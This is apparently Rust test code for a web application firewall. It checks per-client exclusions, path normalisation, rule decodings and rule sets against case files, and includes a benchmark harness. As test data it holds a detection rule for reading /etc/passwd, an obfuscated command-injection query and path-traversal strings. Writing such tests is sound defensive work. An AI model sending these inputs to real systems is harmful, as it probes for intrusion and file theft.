    fn a_client_block_confines_the_exclusion_to_that_client() {
        // The case this exists for: a rule is right, and one client trips it.
        // Everyone else must still be protected by it.
        let ex = for_client(913015, "203.0.113.0/24");
        assert!( ex.silences(&rule(1, Some(913015)), "/admin", ip("203.0.113.9")));
        assert!( ex.silences(&rule(1, Some(913015)), "/admin", ip("203.0.113.255")));
        assert!(!ex.silences(&rule(1, Some(913015)), "/admin", ip("203.0.114.1")),
                "an address outside the block must still be caught by the rule");
        assert!(!ex.silences(&rule(1, Some(913015)), "/admin", ip("198.51.100.7")));
    }

    #[test]
    fn a_single_address_excludes_only_that_address() {
        let ex = for_client(913015, "192.168.1.50");
        assert!( ex.silences(&rule(1, Some(913015)), "/x", ip("192.168.1.50")));
        assert!(!ex.silences(&rule(1, Some(913015)), "/x", ip("192.168.1.51")));
    }

    #[test]
    fn no_client_block_still_means_every_client() {
        // Every row written before the column existed means this, so the
        // absence of a block must not start meaning "nobody".
        let ex = by_number(913015, "");
        for addr in ["203.0.113.9", "192.168.1.50", "::1"] {
            assert!(ex.silences(&rule(1, Some(913015)), "/x", ip(addr)),
                    "{addr} should be covered by an exclusion naming no client");
        }
    }

    #[test]
    fn a_v4_client_is_not_matched_by_a_v6_block_or_the_reverse() {
        // Cidr::contains refuses to cross families; asserted here because an
        // exclusion crossing them would be a hole rather than a mismatch.
        let v6 = for_client(913015, "::/0");
        assert!(!v6.silences(&rule(1, Some(913015)), "/x", ip("203.0.113.9")));
        let v4 = for_client(913015, "0.0.0.0/0");
        assert!(!v4.silences(&rule(1, Some(913015)), "/x", ip("::1")));
    }

    #[test]
    fn the_client_block_narrows_rather_than_replaces_the_path() {
        // Both conditions must hold. An exclusion naming a path and a client
        // applies where they intersect, not where either matches.
        let ex = Exclusion {
            external_id: Some(913015),
            rule_id: None,
            path_prefix: "/admin/".into(),
            client: crate::forwarded::Cidr::parse("203.0.113.0/24"),
        };
        assert!( ex.silences(&rule(1, Some(913015)), "/admin/x", ip("203.0.113.9")));
        assert!(!ex.silences(&rule(1, Some(913015)), "/other",   ip("203.0.113.9")),
                "right client, wrong path");
        assert!(!ex.silences(&rule(1, Some(913015)), "/admin/x", ip("198.51.100.7")),
                "right path, wrong client");
    }

    #[test]
    fn a_row_naming_neither_rule_silences_nothing() {
        // The CHECK constraint makes this unreachable through the database.
        // If it were ever reached, the safe reading of "no rule named" is no
        // rule silenced — not every rule silenced.
        let ex = Exclusion { external_id: None, rule_id: None, path_prefix: "".into(), client: None };
        assert!(!ex.silences(&rule(1, Some(913015)), "/x", ip("203.0.113.9")));
        assert!(!ex.silences(&rule(1, None),         "/x", ip("203.0.113.9")));
    }
}

// ─── Measurement harness ─────────────────────────────────
//
// Not a test of behaviour: a repeatable measurement of what inspection costs per
// request — see docs/design/proxy-performance.md. Ignored by default because it
// is slow and its numbers only mean anything from a release build:
//
//     cargo test --release bench_ -- --ignored --nocapture
//
// It builds a throwaway database through the real migrations, installs N rules
// cycled from the shipped rule sets, and drives the modules exactly as the
// pipeline does. The request is benign — a percent-encoded query and a JSON
// body — because a hostile one stops at the first block rule and understates
// what a full pass over the rules costs.
#[cfg(test)]
mod bench {
    use super::*;
    use crate::modules::{geoip::GeoIpModule, InspectionModule, RequestContext};
    use std::time::{Duration, Instant};

    const WARMUP: usize = 30;
    const ROUNDS: usize = 300;

    /// Every (zone, pattern) in the shipped sets, so the patterns being timed
    /// are the ones that actually run rather than something written to be fast.
    fn shipped_rules() -> Vec<(String, String)> {
        let mut paths: Vec<_> = std::fs::read_dir("rules")
            .expect("rules/ — run from the repository root")
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .filter(|p| p.to_string_lossy().ends_with(".rules.toml"))
            .collect();
        paths.sort();

        let mut out = Vec::new();
        for p in paths {
            let table: toml::Table = std::fs::read_to_string(&p).unwrap().parse().unwrap();
            for r in table.get("rules").and_then(|r| r.as_array()).into_iter().flatten() {
                let zone = r.get("zone").and_then(|v| v.as_str()).unwrap_or("ANY");
                if let Some(pattern) = r.get("pattern").and_then(|v| v.as_str()) {
                    out.push((zone.to_string(), pattern.to_string()));
                }
            }
        }
        assert!(!out.is_empty(), "no rules found under rules/");
        out
    }

    fn remove_db(path: &std::path::Path) {
        for suffix in ["", "-wal", "-shm"] {
            let _ = std::fs::remove_file(format!("{}{suffix}", path.display()));
        }
    }

    /// A file database, not `sqlite::memory:` — an in-memory database is a
    /// separate one per pooled connection, so migrating one connection and
    /// querying another would time queries against an empty schema.
    async fn seeded(rule_count: usize) -> (SqlitePool, i64, std::path::PathBuf) {
        let path = std::env::temp_dir()
            .join(format!("easywaf-bench-{}-{rule_count}.db", std::process::id()));
        remove_db(&path);
        let db = crate::db::init(&format!("sqlite://{}", path.display())).await;

        let policy_id = sqlx::query(
            "INSERT INTO policies (name, rule_engine, score_threshold) VALUES ('bench', 'On', 1000000)",
        )
        .execute(&db).await.unwrap().last_insert_rowid();

        let site_id = sqlx::query(
            "INSERT INTO sites (name, server_name, waf_policy_id) VALUES ('bench', 'bench.example', ?)",
        )
        .bind(policy_id)
        .execute(&db).await.unwrap().last_insert_rowid();

        let shipped = shipped_rules();
        let mut tx = db.begin().await.unwrap();
        for i in 0..rule_count {
            let (zone, pattern) = &shipped[i % shipped.len()];
            // action 'score' throughout, so no rule ends the loop early.
            sqlx::query(
                "INSERT INTO waf_rules (policy_id, name, zone, pattern, score, action, enabled)
                 VALUES (?, ?, ?, ?, 1, 'score', 1)",
            )
            .bind(policy_id).bind(format!("bench {i}")).bind(zone).bind(pattern)
            .execute(&mut *tx).await.unwrap();
        }
        tx.commit().await.unwrap();
        (db, site_id, path)
    }

    fn request(site_id: i64) -> RequestContext {
        let mut headers = axum::http::HeaderMap::new();
        for (k, v) in [
            ("user-agent",   "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"),
            ("accept",       "application/json"),
            ("content-type", "application/json"),
            ("cookie",       "session=abc123; theme=dark"),
        ] {
            headers.insert(k, v.parse().unwrap());
        }
        RequestContext {
            site_id,
            site_name:  "bench".into(),
            client_ip:  "203.0.113.9".parse().unwrap(),
            method:     "POST".into(),
            path:       "/api/search".into(),
            query:      Some("q=red%20running%20shoes&size=42&sort=price%20asc".into()),
            version:    axum::http::Version::HTTP_11,
            headers,
            body:       bytes::Bytes::from_static(
                br#"{"user":"alice","comment":"looking for something in blue","items":[1,2,3]}"#,
            ),
        }
    }

    fn micros(total: Duration) -> f64 {
        total.as_secs_f64() * 1e6 / ROUNDS as f64
    }

    /// Warm up, then time ROUNDS iterations of an async body, in µs per round.
    macro_rules! per_round {
        ($body:expr) => {{
            for _ in 0..WARMUP { $body; }
            let start = Instant::now();
            for _ in 0..ROUNDS { $body; }
            micros(start.elapsed())
        }};
    }

    #[tokio::test]
    #[ignore]
    async fn bench_per_request_cost() {
        if cfg!(debug_assertions) {
            eprintln!("\nnote: debug build — these numbers are not comparable; use --release");
        }
        println!("\n{:>6}  {:>11}  {:>11}  {:>11}",
                 "rules", "reads µs", "waf µs", "geoip µs");

        for n in [138usize, 1000, 5000] {
            let (db, site_id, path) = seeded(n).await;
            let ctx = request(site_id);
            let waf = WafModule::new(db.clone());
            let geo = GeoIpModule::new(db.clone());

            // The three reads inspection makes when the configuration changes,
            // timed on their own for reference.
            let db_work = per_round!({
                let p = get_site_policy(&db, site_id).await.expect("policy");
                let _ = get_rules(&db, p.id).await;
                let _ = get_exclusions(&db, p.id).await;
            });
            let waf_total = per_round!({ let _ = waf.inspect(&ctx).await; });
            let geo_total = per_round!({ let _ = geo.inspect(&ctx).await; });

            println!("{:>6}  {:>11.0}  {:>11.0}  {:>11.0}",
                     n, db_work, waf_total, geo_total);

            db.close().await;
            remove_db(&path);
        }
    }
}

/// A rule's decodings as the database holds them, loaded and run by the
/// module, as a request meets them.
#[cfg(test)]
mod decoded_rules {
    use super::*;
    use crate::modules::InspectionModule;

    #[tokio::test]
    async fn a_rules_decodings_are_loaded_and_applied() {
        let path = std::env::temp_dir().join(format!("easywaf-decoded-{}.db", std::process::id()));
        for suffix in ["", "-wal", "-shm"] {
            let _ = std::fs::remove_file(format!("{}{suffix}", path.display()));
        }
        let db = crate::db::init(&format!("sqlite://{}", path.display())).await;
        let policy = sqlx::query("INSERT INTO policies (name, rule_engine, score_threshold) VALUES ('d', 'On', 1000)")
            .execute(&db).await.unwrap().last_insert_rowid();
        let site = sqlx::query("INSERT INTO sites (name, server_name, waf_policy_id) VALUES ('d', 'd.example', ?)")
            .bind(policy).execute(&db).await.unwrap().last_insert_rowid();
        for (name, transforms, conditions) in [
            ("decoded",     "cmdLine", "[]"),
            ("as it is",    "",        "[]"),
            ("unknown",     "rot13",   "[]"),
            ("a condition", "",        r#"[{"zone":"ARG:cmd","pattern":"^cat/","transforms":["urlDecodeUni","cmdLine"]}]"#),
        ] {
            sqlx::query("INSERT INTO waf_rules (policy_id, name, zone, pattern, score, action, enabled, transforms, conditions)
                         VALUES (?, ?, 'ARG', 'cat/etc/passwd', 1, 'score', 1, ?, ?)")
                .bind(policy).bind(name).bind(transforms).bind(conditions)
                .execute(&db).await.unwrap();
        }
        // The last one's first condition matches as it is, too: the decoding
        // is on its second.
        sqlx::query("UPDATE waf_rules SET pattern = 'pass' WHERE name = 'a condition'").execute(&db).await.unwrap();

        let ctx = RequestContext {
            site_id: site,
            site_name: "d".into(),
            client_ip: "203.0.113.9".parse().unwrap(),
            method: "GET".into(),
            path: "/run".into(),
            query: Some("cmd=c%27a%27t+/etc/pass%22%22wd".into()),
            version: axum::http::Version::HTTP_11,
            headers: axum::http::HeaderMap::new(),
            body: bytes::Bytes::new(),
        };
        let findings = match WafModule::new(db.clone()).inspect(&ctx).await {
            ModuleDecision::Alert { findings, .. } => findings,
            other => panic!("expected an alert, got {other:?}"),
        };
        let mut hit: Vec<&str> = findings.hits.iter().map(|h| h.name.as_str()).collect();
        hit.sort();
        assert_eq!(hit, ["a condition", "decoded"]);
        db.close().await;
        for suffix in ["", "-wal", "-shm"] {
            let _ = std::fs::remove_file(format!("{}{suffix}", path.display()));
        }
    }
}

/// A rule reading a list reads the policy's, and CRS's default where the
/// policy sets none.
#[cfg(test)]
mod policy_lists {
    use super::*;
    use crate::modules::InspectionModule;

    #[tokio::test]
    async fn a_rule_reads_its_policys_list() {
        let path = std::env::temp_dir().join(format!("easywaf-lists-{}.db", std::process::id()));
        let remove = || for suffix in ["", "-wal", "-shm"] {
            let _ = std::fs::remove_file(format!("{}{suffix}", path.display()));
        };
        remove();
        let db = crate::db::init(&format!("sqlite://{}", path.display())).await;
        let policy = sqlx::query("INSERT INTO policies (name, rule_engine, score_threshold) VALUES ('l', 'On', 1000)")
            .execute(&db).await.unwrap().last_insert_rowid();
        let site = sqlx::query("INSERT INTO sites (name, server_name, waf_policy_id) VALUES ('l', 'l.example', ?)")
            .bind(policy).execute(&db).await.unwrap().last_insert_rowid();
        sqlx::query("INSERT INTO waf_rules (policy_id, name, zone, pattern, negate, score, action, enabled)
                     VALUES (?, 'method', 'METHOD', '^%{allowed_methods}$', 1, 1, 'score', 1),
                            (?, 'unknown list', 'METHOD', '^%{allowed_cheeses}$', 0, 1, 'score', 1)")
            .bind(policy).bind(policy).execute(&db).await.unwrap();

        let waf = WafModule::new(db.clone());
        let ctx = |method: &str| RequestContext {
            site_id: site,
            site_name: "l".into(),
            client_ip: "203.0.113.9".parse().unwrap(),
            method: method.into(),
            path: "/remote.php/dav".into(),
            query: None,
            version: axum::http::Version::HTTP_11,
            headers: axum::http::HeaderMap::new(),
            body: bytes::Bytes::new(),
        };
        let hits = |d: ModuleDecision| match d {
            ModuleDecision::Alert { findings, .. } => findings.hits.into_iter().map(|h| h.name).collect::<Vec<_>>(),
            ModuleDecision::Pass => Vec::new(),
            other => panic!("unexpected {other:?}"),
        };
        assert_eq!(hits(waf.inspect(&ctx("PROPFIND")).await), ["method"], "CRS's default allows no PROPFIND");
        assert!(hits(waf.inspect(&ctx("GET")).await).is_empty());

        sqlx::query("INSERT INTO policy_values (policy_id, name, value) VALUES (?, 'allowed_methods', 'GET PROPFIND')")
            .bind(policy).execute(&db).await.unwrap();
        // The configuration is read again once its generation has moved on,
        // which is checked at most once per MAX_AGE.
        tokio::time::sleep(crate::modules::generation::MAX_AGE + std::time::Duration::from_millis(100)).await;
        assert!(hits(waf.inspect(&ctx("PROPFIND")).await).is_empty(), "the policy's own list was not read");
        assert_eq!(hits(waf.inspect(&ctx("POST")).await), ["method"]);
        db.close().await;
        remove();
    }
}

#[cfg(test)]
mod exclusion_path_tests {
    use super::{path_as_forwarded, under_prefix};

    #[test]
    fn a_prefix_covers_whole_segments_only() {
        assert!(under_prefix("/files", "/files"));
        assert!(under_prefix("/files/report", "/files"));
        assert!(under_prefix("/files/report", "/files/"));
        assert!(!under_prefix("/filesystem/x", "/files"), "a longer name is not below the prefix");
        assert!(!under_prefix("/other", "/files"));
        assert!(under_prefix("/anything", ""), "no prefix covers every path");
    }

    #[test]
    fn a_path_is_matched_as_the_backend_receives_it() {
        // Each of these reaches the upstream as /download, so none of them may
        // count as being under /files.
        for sneaky in ["/files/../download", "/files/%2e%2e/download", "/files/%2E%2E/download",
                       "/files/./../download", "/files/sub/../../download"] {
            let p = path_as_forwarded(sneaky);
            assert_eq!(p, "/download", "{sneaky}");
            assert!(!under_prefix(&p, "/files"), "{sneaky} was treated as under /files");
        }
        // An ordinary path is unchanged.
        assert_eq!(path_as_forwarded("/files/report.pdf"), "/files/report.pdf");
        assert_eq!(path_as_forwarded("/files/caf%C3%A9"), "/files/caf%C3%A9");
    }
}

// ─── A set against its cases ─────────────────────────────
//
// A set that is not bundled has no rules/ file for the tests above to read,
// and a pattern checked with some other regular-expression engine has not been
// checked. This runs any set file against a file of cases through the forms
// the engine itself builds:
//
//   EASYWAF_SET=../EasyWAF-rules/sets/1050-exploit-probes.rules.toml \
//   EASYWAF_CASES=../EasyWAF-rules/cases/1050-exploit-probes.cases \
//   cargo test a_set_does_what_its_cases_say -- --nocapture
//
// Without both variables it does nothing. A case is one line:
//
//   <rule id | pass> <TAB> <URL | BODY | HEADERS> <TAB> <text>
//
// A rule id says that rule must match; `pass` says no rule of the set may.
// The middle column is where the text arrives, and a rule sees it when its own
// zone covers that: a URL arrives in URL, in ARGS (its query) and in ANY.
#[cfg(test)]
mod set_cases {
    use super::{Parts, Whole};
    use crate::modules::targets::{Compiled, CompiledCondition};

    struct Rule {
        id:    i64,
        conds: Compiled,
    }

    impl Rule {
        /// As the engine decides it: every condition holds.
        fn holds(&self, whole: &Whole, parts: &Parts) -> bool {
            crate::modules::targets::all_hold(&self.conds, whole, parts)
        }
    }

    fn rules(path: &str) -> Vec<Rule> {
        let table: toml::Table = std::fs::read_to_string(path)
            .unwrap_or_else(|e| panic!("{path}: {e}"))
            .parse()
            .unwrap_or_else(|e| panic!("{path}: {e}"));
        table.get("rules").and_then(|r| r.as_array()).into_iter().flatten()
            .map(|r| {
                let id = r.get("id").and_then(|v| v.as_integer()).expect("a rule without an id");
                let table = r.as_table().expect("a rule that is not a table");
                let conds = crate::modules::targets::table_conditions(table)
                    .unwrap_or_else(|e| panic!("rule {id}: {e}"))
                    .iter()
                    .map(|c| CompiledCondition::new(c).unwrap_or_else(|e| panic!("rule {id}: {e}")))
                    .collect();
                Rule { id, conds }
            })
            .collect()
    }

    /// The request a case describes; see `set_check::case_request`.
    fn request(arrives: &str, text: &str) -> crate::modules::RequestContext {
        crate::set_check::case_request(arrives, text).unwrap_or_else(|e| panic!("{e}"))
    }

    /// Every condition must hold; a negated one holds where its pattern
    /// matches nothing, including a header the request does not have.
    #[test]
    fn a_rule_holds_only_where_every_condition_does() {
        let path = std::env::temp_dir().join(format!("easywaf-conditions-{}.rules.toml", std::process::id()));
        std::fs::write(&path, r#"
[set]
id = "t"
[[rules]]
id = 1
zone = "URL"
pattern = '(?i)/xmlrpc\.php'
[[rules.and]]
zone = "METHOD"
pattern = '^POST$'
[[rules.and]]
zone = "BODY"
pattern = 'pingback\.ping'
[[rules.and]]
zone = "HEADER:Referer"
pattern = '.'
negate = true

[[rules]]
id = 2
zone = "METHOD"
pattern = '^(?:GET|HEAD|POST)$'
negate = true
"#).unwrap();
        let rules = rules(path.to_str().unwrap());
        let _ = std::fs::remove_file(&path);
        let fired = |method: &str, path: &str, body: &str, referer: Option<&str>| -> Vec<i64> {
            let mut ctx = request("BODY", body);
            ctx.method = method.into();
            ctx.path = path.into();
            if let Some(r) = referer {
                ctx.headers.insert("referer", r.parse().unwrap());
            }
            let (whole, parts) = (Whole::of(&ctx, &ctx.body), Parts::new(&ctx, &ctx.body));
            rules.iter().filter(|r| r.holds(&whole, &parts)).map(|r| r.id).collect()
        };
        assert_eq!(fired("POST", "/xmlrpc.php", "<methodName>pingback.ping</methodName>", None), [1]);
        assert!(fired("GET", "/xmlrpc.php", "pingback.ping", None).is_empty(), "the method condition did not hold it back");
        assert!(fired("POST", "/xmlrpc.php", "system.listMethods", None).is_empty(), "the body condition did not");
        assert!(fired("POST", "/xmlrpc.php", "pingback.ping", Some("https://x/")).is_empty(), "the negated one did not");
        assert_eq!(fired("TRACE", "/", "", None), [2], "a negated first condition did not hold");
    }

    #[test]
    fn a_set_does_what_its_cases_say() {
        let (Ok(set), Ok(cases)) = (std::env::var("EASYWAF_SET"), std::env::var("EASYWAF_CASES")) else {
            return;
        };
        let rules = rules(&set);
        let text = std::fs::read_to_string(&cases).unwrap_or_else(|e| panic!("{cases}: {e}"));

        let mut wrong = Vec::new();
        let mut exercised = std::collections::BTreeSet::new();
        let mut checked = 0;
        for (n, line) in text.lines().enumerate() {
            if line.trim().is_empty() || line.starts_with('#') {
                continue;
            }
            let parts: Vec<&str> = line.splitn(3, '\t').collect();
            let [expect, arrives, sample] = parts[..] else {
                panic!("{cases}:{}: expected three tab-separated columns", n + 1);
            };
            checked += 1;

            // Through the same matching a live request goes through.
            let ctx = request(arrives, sample);
            let (whole, parts) = (Whole::of(&ctx, &ctx.body), Parts::new(&ctx, &ctx.body));
            let matched: Vec<i64> = rules.iter()
                .filter(|r| r.holds(&whole, &parts))
                .map(|r| r.id)
                .collect();

            if expect == "pass" {
                if !matched.is_empty() {
                    wrong.push(format!("line {}: {matched:?} matched, and nothing should: {sample}", n + 1));
                }
            } else {
                let id: i64 = expect.parse()
                    .unwrap_or_else(|_| panic!("{cases}:{}: {expect:?} is neither a rule id nor `pass`", n + 1));
                exercised.insert(id);
                if !matched.contains(&id) {
                    wrong.push(format!("line {}: rule {id} did not match (matched: {matched:?}): {sample}", n + 1));
                }
            }
        }

        let untested: Vec<i64> = rules.iter().map(|r| r.id).filter(|id| !exercised.contains(id)).collect();
        println!("{checked} cases against {} rules", rules.len());
        assert!(wrong.is_empty(), "\n{}", wrong.join("\n"));
        assert!(untested.is_empty(), "no case shows these rules matching anything: {untested:?}");
    }
}
